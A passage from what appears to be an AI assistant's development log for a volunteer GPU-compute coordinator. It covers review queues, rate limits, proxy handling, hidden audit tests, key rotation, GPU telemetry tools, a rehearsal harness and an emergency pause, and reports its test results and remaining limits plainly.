- Tests went from 168 to 177, all passing. I switched off seven parts one at a time (the new diary entry, the revoked-rig exception, the "don't count a timeout twice" check, judging on the latest pick, keeping the entry private, the health warning, counting only audit jobs) and a test failed every time. I also ran it for real: started the coordinator, enrolled a rig with an invite code, and its trust report showed all zeros, the health page showed no dropouts and no warnings, and the report was refused (403) without the operator password. Still software only: no real GPU yet.

**What you learned**
1. **Two ways to game a lottery.** You can try to win more draws (fixed earlier by picking at random) or throw away the tickets you don't like. Random picks fix the first; counting what each rig throws away makes the second visible.
2. **Count first, decide later.** A number with no automatic consequence is safe to add today. Deciding what it should *do* (more checks? a warning to the owner?) is a fairness question, so it waits for you.
3. **Same symptom, different causes.** A rig with a flaky Wi-Fi connection and a rig dodging checks both "drop" audits. Good monitoring says what it saw, not what it thinks it means.
4. **Avoid double counting.** One event (a timeout) can show up in two places in the diary. Each drop is counted from exactly one kind of entry, and a test checks that.

## 2026-11-22 (15:15 UTC): One list of held results that need a person

**Shipped**
- **An operator review queue** (`GET /v1/operator/review`, or `python -m app.review` on the coordinator machine). When a result's points are "held", the software has spotted a problem. Some of those it can settle itself (a third rig breaks the tie), but some it can't. Until now those just sat there and you'd have had to dig through the audit list and the diary to find them. Now there is one list, and each held case has a **stage**:
  - **needs_review:** nothing in the software will settle it. Three kinds: a disagreement whose tie-breaker never ran (often because only two rigs were online) or was never scheduled; three runs with three different answers; and a rig that failed a hidden test job.
  - **waiting:** a tie-breaker is queued or running. Check back later.
  - **decided_by_majority:** two answers agreed against one. Listed so you can spot-check, because two rigs working together can outvote an honest one.
- **Every answer side by side.** Each case shows the input, every rig's answer (and the expected answer for a hidden test), the rig, its owner label and strike count, **which answers agree** using the same rule the audits use (spacing differences don't count), how many points are held and for how long. `--all` adds the waiting and majority cases; `--json` prints everything.
- **The health page nudges you.** `/v1/operator/health` now has `review` counts and a warning like "1 held case(s) need a person" whenever something is stuck.
- **It only looks.** Nothing in the queue changes a status, a point or the diary, and there is no "override" button. What your verdict on a case should do to its points is part of scoring v2, which is still your decision (added to your to-do list). It shows answers and hidden tests' expected answers, so it needs the operator password and is never written to the logs.
- Tests went from 177 to 190, all passing. I switched off nine parts one at a time (the "waiting" stage, using the task's tolerance rule, counting only held points, sorting the stuck cases first, the health warning, the operator password, the "needs a person only" filter, three-way disagreements needing a person, strike counts) and a test failed every time. I also ran it for real: started the coordinator, enrolled two rigs with invite codes, had them disagree on an AI job (with a fake pinned model file, since there's no GPU or llama.cpp here) and had one fail a hidden test. The queue was refused (403) without the password; with it, it showed the failed test as `needs_review` and the disagreement as `waiting` (no third rig for the tie-breaker), 3 points held; the health page warned; the public ledger and the server log contained none of the answers. Still software only: no real GPU yet.

**What you learned**
1. **Automation should know when to stop.** A good checking system settles the easy cases itself and hands the rest to a person with everything they need on one screen, instead of guessing.
2. **"Held" isn't one thing.** Waiting for a tie-breaker, stuck with no tie-breaker, and outvoted all look like "held" in the public ledger, but only some of them need you. The stage tells them apart.
3. **A failed hidden test isn't automatically cheating.** The rig might have the wrong model file, or real GPUs might give slightly different answers (we won't know until the RX 470s run). That's why it goes to a person instead of straight to a penalty.
4. **Look first, decide the rules later.** Seeing real stuck cases side by side is the best way to decide what a reviewer's verdict should do to points (scoring v2).

## 2026-11-22 (16:20 UTC): Only you (or a program you trust) can queue jobs, and nobody can flood or guess their way in

**Shipped**
- **Closed a points loophole.** Until now, *anyone* who could reach the coordinator could add a job with `POST /v1/jobs`, including a rig. A rig could add a job worth 1000 simulated points while the queue was empty, pick it up itself and get paid. Now adding a job needs a password-like token: either your operator token, or a new **submitter token** (`SUBMITTER_TOKEN` in `.env`). The submitter token can do exactly one thing, add normal jobs. It can't see hidden tests, answers, audits or reward reports, and can't sign up rigs, so a program that feeds in work never needs your operator token. A rig's own key doesn't work there at all.
- **A speed limit per address.** Each address that talks to the coordinator gets 240 requests a minute by default (`RATE_LIMIT_PER_MINUTE`). Go over and the reply is `429 Too Many Requests` with a `Retry-After` saying how many seconds to wait. The demo worker now waits as told (never more than 60 s at a time, a few times) and then carries on.
- **A lock-out for guessers.** If one address sends 10 wrong keys, tokens or invite codes within 10 minutes (`AUTH_FAILURE_LIMIT`, `AUTH_FAILURE_WINDOW_SECONDS`), it's refused everywhere until the oldest mistake is 10 minutes old. Forgetting to send a key at all doesn't count, because that's a setup mistake, not a guess.
- **`/health` always answers**, so a monitoring service can't be locked out by someone else's traffic.
- **Addresses stay out of the logs.** Log lines about limits carry a short `client_tag` (a scrambled stand-in that's the same for one address until the next restart), never the address. Your operator health page shows the real address of anyone locked out, with a warning, so you can block it in a firewall if you want.
- Tests went from 190 to 210, all passing. I switched off 13 rules one at a time (the token check, counting each kind of wrong password, not counting missing ones, the `/health` exception, the lock-out, the speed limit, the refill cap, forgetting old mistakes, hiding the address in logs, the health warning, a submitter header sent when no submitter token is set) and a test failed every time. The first round found two rules that no test covered, so I added tests for them. I also ran it for real: no token got `403`, the submitter token got `200` (and `403` on an operator page), a demo rig finished the job, the rig's own 1000-point job was refused, three wrong passwords locked the address out (`429`, wait 600 s) while `/health` still answered, and the operator health page, opened from a second address, named it. A second run at 5 requests a minute refused the 6th with "wait 12 s". Still software only: no real GPU yet.

**What you learned**
1. **Ask "who is allowed to do this?" for every button.** The job queue checked rigs carefully but let anyone add jobs, and adding a job decided how many points it paid. A small open door next to a locked one is still an open door.
2. **Give each program the smallest key that does its job.** Your operator token opens everything, including hidden tests' answers. A separate "add jobs only" token means a leaked job-feeder doesn't leak your tests.
3. **A speed limit is a bucket.** Each address starts with 240 tokens, every request spends one, and tokens drip back in at 4 per second. That allows short bursts but not a steady flood.
4. **Lock-outs have a cost.** Everyone behind your home router looks like one address to the coordinator, so one rig with a wrong key could lock your other rig out for 10 minutes. That's why the limit is generous, missing keys don't count, and a restart clears it.

## 2026-11-22 (17:15 UTC): Limits hit the right rig when the coordinator sits behind a proxy

**Shipped**
- **A new setting, `TRUSTED_PROXIES`.** Last session added a speed limit and a lock-out per address. But if you ever put the coordinator behind a "front door" program (nginx, Caddy, a tunnel, a load balancer), every request looks like it came from that front door. All your rigs would share one speed limit, and one rig with a wrong key would lock **all** of them out for 10 minutes. Front doors pass on the real address in a note called `X-Forwarded-For`. Now, if you list your front door in `TRUSTED_PROXIES` (for example `127.0.0.1` when it runs on the same machine), the coordinator reads that note and limits each real rig separately.
- **Nobody else can fake the note.** It's empty by default, and the note is ignored unless the connection really comes from an address you listed. Even through your front door, the note is read from the right-hand end, where your own front door wrote, so a rig that adds a made-up address on the left gets nothing for it. "Trust everyone" (`0.0.0.0/0`) is refused and the coordinator won't start with it.
- **It tells you when the front door isn't set up right.** If requests come through a listed front door without the note, or with junk in it, the operator health page counts them (`rate_limits.proxies`) and says so in plain words.
- **The real rig is the one that's named.** Lock-outs, the log's scrambled `client_tag` and the health page all use the real address, so you'd block the rig, not your own front door. Addresses still never go in the log.
- **Quick start changed by one flag:** start the coordinator with `--no-proxy-headers`. uvicorn (the program that runs the coordinator) has its own version of this feature, quietly switched on for `127.0.0.1`; turning it off leaves one setting in charge instead of two.
- Tests went from 210 to 230, all passing. I switched off 12 rules one at a time (trusting any address, reading from the right, refusing trust-everyone, counting a missing note, stopping at junk, IPv4 seen over IPv6, port numbers, the 20-step cap, working the address out once per request, the health warning, reading the setting, using it at all) and a test failed every time. I also ran it for real: started the coordinator with `TRUSTED_PROXIES=127.0.0.1`, sent three wrong keys as "rig A" through the pretend front door. Rig A was locked out (`429`), "rig B" through the same front door still got in (`200`), rig A pretending to be rig B was still locked out, the health page named rig A's address and warned about one request with no note, and the log had no addresses in it. Still software only: no real GPU yet.

**What you learned**
1. **A front door hides who's knocking.** Behind a proxy, the coordinator only "sees" the proxy. That's fine for security walls, bad for per-person limits.
2. **Only believe a note from someone you trust.** `X-Forwarded-For` is just text anyone can type. It's only worth reading when it arrives straight from your own front door.
3. **Read the note from the end.** Each front door adds what it saw to the right-hand end. Everything to the left could have been written by the visitor, so you walk back from the right and stop at the first address that isn't yours.
4. **One switch, not two.** When two layers (uvicorn and the coordinator) both try to do the same job, they can quietly disagree. Turning one off makes the behaviour easy to reason about.

## 2026-11-22 (18:20 UTC): Hidden tests you can aim at a particular rig

**Shipped**
- **Aimed hidden tests** (threat model #1 and #8). A hidden test is a job where you already know the right answer; a rig that gets it wrong is caught without knowing it. Until now any hidden test went to whichever rig asked first, so you couldn't make sure the brand-new rig, or the one you're suspicious of, was the one that got it. Now `POST /v1/challenges` takes one optional setting:
  - **`target_worker`**: only that rig can take the test, until the test's own deadline, even if it's offline for a while. Nobody else can grab it.
  - **`target_tier`**: `new`, `suspect` or `established` (the trust tiers from 0.5.15). The test goes to a random *active* rig in that tier, worked out when it's handed out. If that rig doesn't pick it up in time, another rig in the same tier gets it. If no rig is in that tier yet, it waits, and the health page tells you.
  - Neither: the old first-come behaviour. Both: refused. An unknown rig gets `404`, a revoked one `409`.
- **The rig still can't tell.** Same job envelope, nothing about the target in it, in the public job view or in the logs. Who was picked is recorded privately, under its own names, so a dodged test doesn't muddle the audit follow-through counts from 0.5.17.
- **Operator view and health page.** `/v1/audits` shows each test's target. `/v1/operator/health` adds `aimed_tests` (open, waiting for a rig) and a warning like "1 aimed hidden test(s) waiting for a rig".
- **Shared ledger copies don't show the aim.** Which tier a rig was in is your private information, so copies drop the target. Copies made with the previous version still check cleanly.
- **Two new self-checks** catch an aimed test taken by the wrong rig (e.g. someone editing the database).
- **It only changes who gets checked, never points.** Results of aimed tests count exactly like any other hidden test.
- Tests went from 230 to 245, all passing. I switched off 19 rules one at a time (only the target may take it, keeping a named rig's test until the deadline, filtering by tier, active rigs only, skipping revoked rigs, separate event names, assigning right away, the old-copy guard, both self-checks, refusing targets on normal jobs, the database upgrade, hiding the events, the 409 and 404, the health warning, passing the target through, one target only, dropping it from copies) and a test failed every time. I also ran it for real: started the coordinator, enrolled three rigs, let rig-a pass a warm-up test (so it's `established`), then aimed a test at tier `new`. It went to rig-c, rig-a was turned away (404), rig-c passed it. A test aimed at the revoked rig-b was refused (409); one aimed at tier `suspect` (nobody there) waited and the health page warned. The public job view showed only `job_created`, `job_leased`, `result_accepted`, the ledger self-check was clean and the server log never mentioned a target. Still software only: no real GPU yet.

**What you learned**
1. **Random checks are fair, aimed checks are useful.** Random spot-checks keep everyone honest on average. Aiming lets you look harder exactly where you're unsure: a rig nobody has vouched for yet, or one that was just caught.
2. **A friend's vouching isn't a test.** A new rig could "graduate" just by being re-checked by a friend's rig that gives the same fake answer. A hidden test with a known answer can't be faked that way, so aiming them at new rigs closes that gap (as long as you create the tests).
3. **Hide the aim, not just the test.** If the rig, the logs or a shared copy revealed who a test was aimed at, a cheater could learn "they're watching me" and behave. So the aim stays in your private records only.
4. **Keep numbers meaning one thing.** A dodged test and a dodged audit look alike, but mixing them would change what the audit follow-through numbers mean. Separate names keep each number honest.

## 2026-11-22 (19:15 UTC): Each kind of job pays a fixed number of points

**Shipped**
- **A points table, `POINTS_TABLE`.** Two sessions ago, adding jobs started needing a token. But whoever held the "add jobs" token (the submitter token) still chose how many simulated points each job paid, anywhere from 0 to 1000. A program with that token, or someone who stole it, could add 1000-point jobs for a friend's rig to pick up. Now you can set one fixed number per kind of job in `prototype/.env`, for example `POINTS_TABLE=demo:sha256=1,llm:generate=10`.
- **With a table, nobody picks the number.** Every new job gets the table's points. A request can leave the number out or send the same number; any other number is refused (`422`) and nothing is added. That goes for your operator token too.
- **Hidden tests can't be spotted by their points.** Hidden tests follow the same table, so a test always pays exactly what normal work of its kind pays. If they paid differently, a cheater could tell "this one's a test" just from the number.
- **Mistakes stop the coordinator at start-up.** The table has to list every kind of job, once each, with a whole number from 0 to 1000. A typo or a missing kind gives a plain error instead of quietly letting some jobs fall back to "pick your own".
- **Off until you set it.** Without a table everything works as before. Your operator health page now shows which rule is on (`points.rule`) and warns while a submitter token is set without a table. Changing the numbers needs a restart; jobs already waiting keep the points they were signed with.
- Tests went from 245 to 270, all passing. I switched off 12 rules one at a time (using the table at all, refusing other numbers, hidden tests using the table, the health warning, the start-up coverage check, refusing a missing kind, a duplicate, a number over 1000, an unknown kind, reading the setting, showing it on the health page, normal jobs using the table) and a test failed every time. I also ran it for real: started the coordinator with `demo:sha256=2`. The submitter asking for 1000 points was refused, leaving the number out gave 2, your hidden test asking for 50 was refused, a demo rig finished the job and the public ledger showed 2 points. After a restart with `demo:sha256=5` a new job paid 5 (ledger total 7). A table missing a kind refused to start. The server log contained no tokens or job text. Still software only: no real GPU yet.

**What you learned**
1. **Whoever sets the price controls the payout.** Locking the door (tokens) wasn't enough while the person coming through it could still write their own paycheck. Fixing the price per kind of job closes that.
2. **Hidden tests have to blend in on every detail.** Same envelope, same deadline, and now the same points. Any one difference can give them away.
3. **Fail loudly at start-up.** A setting with a typo is better refusing to start than silently doing something you didn't mean.
4. **The table decides who picks, not what's fair.** 1 vs 10 points is a guess for now. Once the RX 470s are measured, points could follow real work, like words generated or GPU seconds. Picking the numbers is your call (on your to-do list).

## 2026-11-22 (20:30 UTC): A rig caught cheating no longer has to check other rigs' work

**Shipped**
- **A choice of who checks whom, `AUDITOR_PICK`.** When a result gets a hidden re-run (an audit) or a third opinion (a tie-breaker), the coordinator picks a rig at random. Until now every eligible rig had the same chance, including a rig that had just failed a hidden test. That meant a caught cheater could still "confirm" someone else's fake answer, or be the deciding vote in a two-against-one.
- **`trusted-first`: best record goes first.** With `AUDITOR_PICK=trusted-first` in `prototype/.env`, the pick is still random, but only among the most trusted group that has anyone available: `established` rigs (clean record), then `new` rigs, and a rig with a strike only if nobody else can do it (a check by a doubtful rig still beats no check). Same-owner, switched-off and offline rigs stay excluded as before, and hidden tests you aim at a rig work exactly as before.
- **Off until you choose.** The default stays `uniform` (today's behaviour). Checking work pays the same points as normal work, so `trusted-first` gives established rigs a bigger share of those points. That's a fairness call, so it's on your to-do list. While it's off and some rig has a strike, your operator health page now says that rig can still check others.
- **You can see what happened.** `/v1/audits` shows the rule in force, operator health shows `auditor_pick`, and each private "auditor picked" record now notes which group it came from (`pool=established`). Shared ledger copies still drop those notes. A typo in the setting stops the coordinator at start-up.
- Tests went from 270 to 281, all passing. I switched off 9 rules one at a time (the trusted-first filter, the group order twice, the health warning, reading the setting, refusing bad values, passing the setting through, showing it on `/v1/audits`, the pool note) and a test failed every time. I also started the real server with `trusted-first`: health and `/v1/audits` showed the rule, a bad value refused to start, and the log had no tokens. Still software only: no real GPU yet.

**What you learned**
1. **Who checks matters as much as how often.** Checking a caught rig more often (two days ago) was half the fix. Letting it check others was the other half of the hole.
2. **Every security choice moves money, even pretend money.** Steering checks to trusted rigs also steers the points those checks pay. That's why it's a switch you flip, not something I turned on for you.
3. **Fall back, don't freeze.** If only a doubtful rig is around, using it is better than leaving a result unchecked. The rule picks the best available, never "nobody".
4. **Trust can be gamed too.** A ring that has already earned a clean record gets more checks under this rule, not fewer. Hidden tests with known answers are still the only check a ring can't vote its way past.

## 2026-11-22 (21:45 UTC): A stolen signing key can no longer take over your rigs

**Shipped**
- **The hole.** Every job is signed with the coordinator's private key, and rigs remember ("pin") the matching public key. Since 0.5.16 you can swap that key with a signed "handover note" (old key → new key, signed by both) and rigs follow it on their own. The catch: anyone who *copies* the key file can write that same kind of note, to a key of their own, and every rig would follow them.
- **The fix: a second key that lives in a drawer.** `python -m app.key_rotation make-handover-key --out /media/usb/bnh-handover.key` makes a key whose only job is to sign handover notes. It's meant to sit on a USB stick, never on the coordinator machine. (It refuses to be saved next to the signing key, and never overwrites a file.)
- **Rigs learn it and remember it.** You put the printed public half in `prototype/.env` (`COORDINATOR_HANDOVER_PUBLIC_KEY=...`). The coordinator then announces it, with a signature from its current key so nobody in the middle can swap it. A rig that already trusts the coordinator checks that signature and pins the stick's key next to its other pin. A tampered announcement is ignored, and a pinned key is never swapped automatically.
- **From then on, a handover needs three signatures:** old key, new key, and the stick. A thief with a copy of the key file has the first two, not the third, so pinned rigs refuse and stop. Changing the key yourself is `rotate --handover-key-file <stick>`; once the setting is on, `rotate` refuses to run without the stick, because your rigs would refuse the note.
- **Off until you make the key.** Nothing changes for you or the rigs until you set it up (on your to-do list). Operator health shows which handover key is in force.
- Tests went from 281 to 294, all passing. I switched off 21 rules one at a time (the third-signature check, every check on the announcement, `rotate` needing the right stick, the key-making safety checks, the worker pinning and never-replacing rules, reading the setting, and more) and a test failed every time. I also ran it for real with the server and `demo_worker.py`: the rig pinned the stick's key after a restart; `rotate` without the stick was refused, with it the rig followed and finished a job (1 point); then a fake coordinator built from a copy of the current key file, with a handover to its own key signed by both keys, was refused and the rig's pin didn't move. The server log had no keys or tokens. Still software only: no real GPU yet.

**What you learned**
1. **A key that can replace itself is only as safe as its file.** If the same key both signs jobs and signs "trust my successor", stealing it once means owning the future too.
2. **Split the everyday key from the emergency key.** The signing key has to be online every second. The handover key is needed maybe once a year, so it can be offline, where a hacker on the server can't reach it. Banks and certificate authorities do the same ("root" keys kept offline).
3. **Remembering beats re-asking.** Rigs pin the stick's key once and keep it; a later announcement can't change it. That's why the first contact matters, and why handing rigs both keys in person is still the strongest option.
4. **It narrows the theft, it doesn't undo it.** A thief can still sign jobs until you change the key. The stick lets you change it in a way only you can, which is what ends the theft for every pinned rig.

## 2026-11-22 (22:15 UTC): A tool to read each card's temperature, power and memory

**Shipped**
- **`python -m app.gpu_sensors`.** Phase 3 needs more than "the card shows up": the roadmap asks for temperature, power, VRAM use and stability while a test runs. The amdgpu driver already publishes those numbers as small text files under `/sys/class/drm/cardN/device`. This tool reads them for each card and turns them into plain numbers: °C, watts, MiB used out of total, busy %, current core and memory clock, fan speed, plus the PCI slot so you can match it to the inventory report.
- **One look, or a watch.** With no options it takes one snapshot of every card. With `--card card1 --samples 120 --interval 1 --out gpu1-sensors.json` it reads card1 once a second for two minutes (run it in a second terminal while the test runs on that card), prints a line per reading, and saves the lowest, highest and average of each number. Ctrl-C stops early and keeps what it already read.
- **Plain warnings.** It flags a card that reached 85 °C or came within 5 °C of the driver's own critical limit, VRAM at 90 % or more (the model may not fit reliably), a card not on the `amdgpu` driver, a sensor the driver doesn't expose, and a card that stayed at 0 % busy for the whole watch (meaning your test ran somewhere else).
- **Read-only, like the inventory tool.** It runs no commands, needs no sudo, never writes to those files (no overclocking, fan or power changes), and skips serial numbers. It refuses to overwrite a saved file, and checks that before a long watch starts, not after. Every report says `"proves_inference": false`.
- Tests went from 294 to 341, all passing (47 new, against fake folders laid out like amdgpu's). I switched off 18 rules one at a time (skipping connectors, the read size cap, the power fallback, finding the current clock, the unknown-card warning, the stopped-before-start case, both heat warnings, the VRAM warning, the wrong-driver and non-AMD checks, the idle-card note, keeping readings on Ctrl-C, not sleeping before the first reading, the card filter, the early overwrite check, the card-name check, skipping missing numbers in averages) and a test failed every time. A 19th switch-off (a duplicate error catch) changed nothing because it was redundant, so I removed that line. On this cloud machine, which has no GPU, it correctly reports "No GPU cards found". Still software only: never run on the RX 470s.

**What you learned**
1. **Linux shows hardware as files.** Under `/sys`, the GPU driver publishes live readings as tiny text files (`temp1_input` holds `62000`, meaning 62 °C in thousandths). Reading them is safe; writing some of them changes fan and power settings, which is why this tool only ever reads.
2. **Units hide in the file names.** Temperature is in millidegrees, power in microwatts, memory in bytes. Getting one conversion wrong would make a cool card look like it's on fire, so each one has a test.
3. **Measure while it works, not after.** A card at idle tells you little. The watch mode exists so the numbers cover the actual test, and the "0 % busy" note catches the easy mistake of watching card1 while the job ran on card0.
4. **Numbers about a GPU aren't proof the GPU did the work.** Like the inventory, this tool can't show inference worked. It's the logbook that goes next to a real test run.

## 2026-11-22 (23:20 UTC): A recorder for the first real test on each card

**Shipped**
- **`python -m app.gpu_run`.** The next real step on the rig is a first small test on each card (Track B: "run a minimal smoke test on GPU 0, repeat on GPU 1"). This tool wraps whatever test command you choose and writes down what happened in one JSON file:
  - **Did it work?** Exit code, how long it took, the last 40 lines of its output and error output, and a fingerprint (sha256) of the whole output.
  - **Was the answer right?** Give it the answer you expect (`--expect-file`, compared after ignoring spacing, the same rule as AI jobs; or `--expect-sha256` for an exact match) and it says matched or not. A run that was stopped half-way is never compared.
  - **Exactly what ran?** A fingerprint of the program and of every file named in the command (for example the model file), so someone else can check they're using the same files.
  - **Which card did the work?** It reads every card's busy %, temperature, power and VRAM before, every second during, and after the run. If you said `--card card1` but card0 got busy, it tells you the test most likely ran on card0. If no card got busy, it most likely ran on the CPU.
- **Safety rules.** No shell, no sudo (it refuses `sudo`, `su`, `doas`, `pkexec`, `runuser`), never writes to the driver's files, never overwrites a report (checked before your test starts), stops the test and anything it started after `--timeout` (default 15 minutes) or Ctrl-C. Extra settings passed with `--env` are saved in the report, so names that look like secrets (`TOKEN`, `KEY`, `PASSWORD`...) are refused. Hostname and username are blanked like in the inventory.
- **Honest about what it proves.** Every report says `"proves_inference": false`. One report is a record; it becomes evidence when someone else repeats the same command with the same file fingerprints and gets the same answer.
- Tests went from 341 to 397, all passing (56 new). The "GPU work" in the tests is a small Python program that writes numbers into a fake card folder, so a test can make card0 or card1 look busy. I switched off 20 rules one at a time (stopping the whole process group, refusing secret names in both places, the 10 % busy line, refusing sudo, the early overwrite check, not comparing a stopped run, blanking names, the wrong-card warning, the already-busy warning, trimming the output, the size cap on compared output, hashing files, the exit code, the spacing rule, passing settings through, the VRAM and heat warnings, the timeout itself, upper-case fingerprints) and a test failed every time (for the timeout one, the test hung and was killed). On this cloud machine, which has no GPU, a real run correctly reported "card0 doesn't exist" and refused to overwrite its own report. Still software only: never run on the RX 470s.

**What you learned**
1. **"It ran" and "it ran on the GPU" are different claims.** Programs like llama.cpp quietly fall back to the CPU or pick a different card when the device setting is off. Watching busy % on every card during the run is a cheap way to catch that.
2. **Card numbers aren't always device numbers.** Linux calls them card0/card1; Vulkan numbers its devices separately, and the order can differ. The recorder doesn't guess the mapping, it checks which card actually got busy.
3. **Fingerprint the inputs, not just the output.** A matching answer only means something if you know which program and which model file produced it. Hashing them makes the run repeatable by someone else.
4. **Stop the whole family.** A test program can start helper processes. Stopping only the parent can leave a helper running on the card, so the recorder stops the whole group.

## 2026-11-23 (00:15 UTC): A dress rehearsal for the two-card test

**Shipped**
- **`python -m app.rehearsal`.** Track F (two workers on the two RX 470s) has a checklist: show the coordinator handing work to both workers, show accepted and rejected answers, and try duplicate, malformed, expired and replayed submissions. This tool does that whole checklist from the outside, over the network, the same way real workers talk to the coordinator. It enrolls two workers with one-time codes, hands them tiny jobs one at a time, and tries 28 things, good and bad:
  - **Good:** both workers' honest answers are accepted; the same answer sent twice (a network retry) is accepted as a replay and **paid once**.
  - **Refused by the coordinator:** a changed answer after acceptance, another worker's answer, a job leased to someone else, a broken hash, a missing field, a body that isn't JSON, a "finished before it started" time, an unknown receipt version, no key, a made-up key, a job that doesn't exist, job 3's valid receipt replayed onto job 4, a wrong answer (the job goes back in the queue and the other worker finishes it), answering before claiming, and answering after the deadline.
  - **Refused by the worker itself:** a job someone changed after it was signed, and a job past its deadline.
  - **Afterwards:** the coordinator's own consistency checks are clean, no rehearsal job is left half done, and both rehearsal workers are revoked so their keys are useless.
- **Two ways to run it.** `--local` makes a throwaway coordinator with a temporary database (no setup, about 2 seconds). `--url http://... --allow-writes` runs it against a real coordinator; it refuses without `--allow-writes`, without `OPERATOR_TOKEN` in the environment (never typed on the command line, so it stays out of shell history), and while that coordinator has queued jobs, so the rehearsal workers can't take someone's real work. If a job appears mid-run anyway, it stops without running it. Keys and tokens never go in the report, and it never overwrites a report.
- **Honest about what it proves.** Every report says `"proves_gpu": false` and `"proves_inference": false`. It tests the coordinator's rules with SHA-256 sums done on the CPU. On the rig, it's a quick "are the rules working on this install?" check before the real workers start.
- Tests went from 397 to 409, all passing (12 new). One test runs it against a coordinator that accepts any answer, and the rehearsal correctly flags "wrong answer was accepted". I switched off 9 of the tool's own safety rules one at a time (stopping on someone else's job, the queued-jobs check, never overwriting, waiting when told to slow down, "a run that stopped early never passes", cleaning up the workers, and others) and a test failed every time except one cosmetic one (hiding the coordinator's log lines). I also ran it twice against a real coordinator process on this cloud machine: 28 of 28 both times, about 11 seconds each because the deadline check really waits. Not run on the RX 470 machine yet.

**What you learned**
1. **Test the rules from the outside too.** Each rule already had a unit test inside the code. The rehearsal checks the same rules the way a worker sees them, over the network, on the actual install. That's what catches a wrong setting or an old version on the rig.
2. **A retry is not cheating.** Networks drop replies, so an honest worker may send the same answer twice. The right answer is "accepted, already counted", not an error, and not double points. That's called being *idempotent*.
3. **A replay is a valid message in the wrong place.** Job 3's receipt is genuine, but sending it as the answer to job 4 must fail. The receipt carries job 3's input fingerprint, which is how the coordinator spots it.
4. **Small finding:** two jobs queued in the same second are handed out in random order, not strictly first-come (the tie is broken by the random job id). Harmless today; worth knowing if you ever expect strict order.

## 2026-11-23 (01:20 UTC): One command that says which hardware checks are actually done

**Shipped**
- **`python -m app.phase3_check`.** The rig tools so far each write one report: the inventory (what the machine sees) and one `gpu_run` file per test. Turning those into ticks on the Track B checklist meant reading several JSON files by hand and cross-checking them. This tool does that: give it the inventory and the run files, and it prints the ten Track B items with `[x]` evidenced, `[~]` partly, `[ ]` not yet or `[!]` problem, each with a one-line reason.
- **A smoke test only counts if everything lines up:** the command exited cleanly, its answer matched a known-good answer you supplied, the card it was aimed at got busy and no other card did, that card is on the `amdgpu` driver, and its PCI slot is one the inventory saw (otherwise the file may be from another machine, or the cards were moved).
- **"Repeat on GPU 1" means the same test on a different card.** It compares a fingerprint of the program, the files it used (like the model) and the expected answer, and needs that same fingerprint passing in two different PCI slots. Two runs on one card, or two different tests, don't count.
- **Cards are matched by slot, not by name.** `card0` can become `card1` after a reboot; the slot (`01:00.0`) stays with the physical card.
- **It also flags:** cards that aren't PCI device `1002:67df` (the RX 470's chip; it's shared with the 480/570/580, so it says when only the sticker can tell), Vulkan seeing only a CPU renderer, a render node your user can't open, and lspci, Vulkan and `/dev/dri` disagreeing on how many cards there are.
- **Two items never get a full tick from it:** "stability" and "exact runtime version". It shows peak temperature, power and run time per card, but whether that's stable, and which llama.cpp build you used, are for you to judge and write down.
- **Honest limits.** The report files aren't signed, so this catches mistakes, not a determined faker. A file that says `proves_inference: true` (which the tools never write) is treated as edited. It records each input by file name and sha256, never full paths, and won't overwrite its own output.
- Tests went from 409 to 434, all passing (25 new). The inputs are made by the real inventory code (fed sample `lspci`/`vulkaninfo` text) and the real run recorder (driving fake card folders), so the checker is tested against the actual file formats. I switched off 19 rules one at a time (slot matching, the edited-file check, clean exit, needing an expected answer, wrong answer, wrong driver, card never busy, unknown slot, another card busy, same-test matching, needing a second card, blocked render node, CPU-only Vulkan, wrong PCI driver, non-RX 470 chip, counting copies once, the exit code, keeping sensors at partial) and a test failed every time except one: an early "don't overwrite" check that a later check already covered, so I removed it. On this cloud machine (no GPU) it correctly reports the OS and kernel and "not yet" for everything else. Still software only: no RX 470 output has been checked yet.

**What you learned**
1. **Evidence is a chain, not a single file.** "The test passed on card1" needs the run report *and* the inventory to agree on which physical card that is. One file alone can't show it.
2. **Names move, slots don't.** Linux numbers cards in the order it finds them at boot. The PCI slot is the card's physical address on the motherboard, so it's the safer ID.
3. **"Same test" has to be defined.** Here it means same program, same files and same expected answer. The command line can differ, because pointing the test at card1 instead of card0 often changes a flag.
4. **A checker shouldn't be more confident than its inputs.** Unsigned files can be edited, so the tool calls them consistent, never proven. That's why a second person repeating the run is still the real proof.

## 2026-11-23 (02:30 UTC): An emergency brake, and a plan for when something goes wrong

**Shipped**
- **Emergency pause (`pause-v1`).** One command stops the coordinator handing out work, right away, and it stays stopped even if the server restarts:
  - `POST /v1/operator/pause` with a short reason (operator token), or `python -m app.incident pause --reason "..."` on the server.
  - **Resuming only works on the server:** `python -m app.incident resume --note "what you checked or fixed"`. There's no "resume" over the internet on purpose: if your operator token leaks, a stranger can stop things but can't restart them.
  - **While paused:** no jobs handed out (workers are told "try again in 60 s"), no new jobs or hidden tests (not even yours), no new rigs, no audits assigned. **Still works:** answers for jobs already handed out (so honest work isn't wasted), revoking a rig, and the health pages.
  - **Fair to rigs:** if a rig had been picked to audit something and the pause ran past its time limit, it gets a fresh window afterwards instead of a "didn't show up" mark.
  - The public `/health` page says "paused" (never why); the operator health page shows the reason and a warning. The reason never goes in the logs, and shared ledger copies keep only the fact that a pause happened.
- **Draft incident response plan:** [`docs/INCIDENT-RESPONSE.md`](INCIDENT-RESPONSE.md). The first 15 minutes for any incident, who does what (three blanks for you), and step-by-step playbooks for a leaked worker key, a leaked operator token, a copied signing key, a bug paying wrong points, a hacked GitHub/Netlify/domain/social account, and someone impersonating the project. It only uses commands that exist and were tested. Casino, wallet and chain incidents are explicitly out of scope until those exist.
- Tests went from 434 to 454, all passing (20 new). I switched off 17 of the new rules one at a time and a test failed every time. One test is a "control": the same wait without a pause does count against the rig, which proves the fresh-window rule is what makes the difference. Also run on a real coordinator process here: paused over HTTP, job creation refused with `503`, status and resume from the command line, and the reason didn't appear in the log. Software only, like everything else on the worker side.

**What you learned**
1. **Easy to stop, hard to restart.** Make the safe action (stopping) available from anywhere, and the risky one (restarting) need access to the machine. A stolen password then can only make things quieter.
2. **Pausing beats unplugging.** Killing the server also kills the tools you need during an incident (health page, revoking a rig) and loses honest work in progress. A pause keeps those.
3. **Store the switch where the history is.** The pause is a line in the same audit trail as everything else, so it survives restarts and you can later see exactly when it started and ended.
4. **A pause shouldn't punish bystanders.** Any rule with a timer (here, "pick up your audit within 2 minutes") needs to know the clock stopped, or the pause shows up as someone else's fault.

## 2026-11-23 (03:15 UTC): Catching a rewritten history between two ledger copies

**Shipped**
